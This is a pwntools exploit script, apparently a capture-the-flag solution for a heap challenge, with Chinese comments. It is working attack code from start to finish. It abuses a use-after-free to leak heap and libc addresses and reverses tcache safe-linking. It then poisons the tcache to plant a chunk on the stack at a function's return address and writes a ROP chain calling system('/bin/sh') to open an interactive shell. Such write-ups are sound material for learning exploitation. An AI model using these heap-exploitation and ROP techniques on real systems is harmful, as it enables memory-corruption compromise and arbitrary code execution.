from pwn import *


def create(size):
    r.sendlineafter(b">>> ", b'1')
    r.sendlineafter(b"size: ", str(size).encode())

def delete(idx):
    r.sendlineafter(b">>> ", b'4')
    r.sendlineafter(b"index: ", str(idx).encode())

def set_info(idx, data):
    r.sendlineafter(b">>> ", b'3')
    r.sendlineafter(b"index: ", str(idx).encode())
    r.sendlineafter(b"data: ", data)

def get(idx):
    r.sendlineafter(b">>> ", b'2')
    r.sendlineafter(b"index: ", str(idx).encode())


r = remote("chals1", 48763)
# r = process("./dist/share/chal")

# context.log_level = 'debug'


# ========= 算出 gift() 的 return address =========
r.recvuntil(b'gift: ')
leakstack = int(r.recvline().strip()[:-1], 16) << 4
retaddr = leakstack + 0x30
print("leakstack: ", hex(leakstack))


# ========= UAF =========
print("[>] UAF")
create(0x60)    # idx = 0
create(0x60)    # idx = 1
delete(0)
delete(1)
get(0)          # 讀 idx = 0 殘留的資料
r.recvuntil(b']: ')
leakheap = u64(r.recv(5).ljust(8,b'\x00'))  # 補 \0 補到 8 bytes 

heapbase = leakheap << 12       # 還原 tcache 的 safe-linking 保護

chunk1_ptr_addr = heapbase + 0x290 + 0x10   # 0x10 bytes chunk header
chunk2_ptr_addr = heapbase + 0x300 + 0x10

dec_retaddr = retaddr ^ (chunk2_ptr_addr >> 12) # 偽造的 fd 值，依「存放位置」重新 safe-linking 
set_info(1,p64(dec_retaddr))            # 偽造 idx = 1 的 free chunk 的 fd 指向 return address


# ========= 洩漏 libc 位址 =========
print("[>] Leak libc")
create(0x60)   # idx2   \
create(0x60)   # idx3   / 被下毒的 tcache list 
               # 之後會在 gift() 的 stack frame 上

create(0x600)  # idx4  夠大的 chunk，free 後會進 unsorted bin
create(0x20)   # idx5  墊檔，避免跟 top chunk 合併
delete(4)
get(4)
r.recvuntil(b']: ')
leaklibc = u64(r.recv(6).ljust(8,b'\x00'))

# # ========= get addresses ========= 
# libc_path, libcbase = next(
#     (path, base) for path, base in r.libs().items() if "libc.so.6" in path
# )
# offset = leaklibc - libcbase        # 0x204b20
# print("offset: "+hex(offset))


libcbase = leaklibc - 0x204b20

print("leaklibc:", hex(leaklibc))
print("libcbase:", hex(libcbase))
print("libc aligned:", libcbase % 0x1000 == 0)


# ========= Tcache poisoning =========
print("[>] Tcache poisoning")
libc_system = libcbase +  0x58750
pop_rdi = libcbase +  0x10f84b
ret = libcbase +  0x28a92
binsh = libcbase +  0x1cc42f

set_info(3, b'A'*0x8 + p64(pop_rdi) + p64(binsh) + p64(ret) + p64(libc_system))

r.sendlineafter(b'>>> ', b'5')
r.interactive()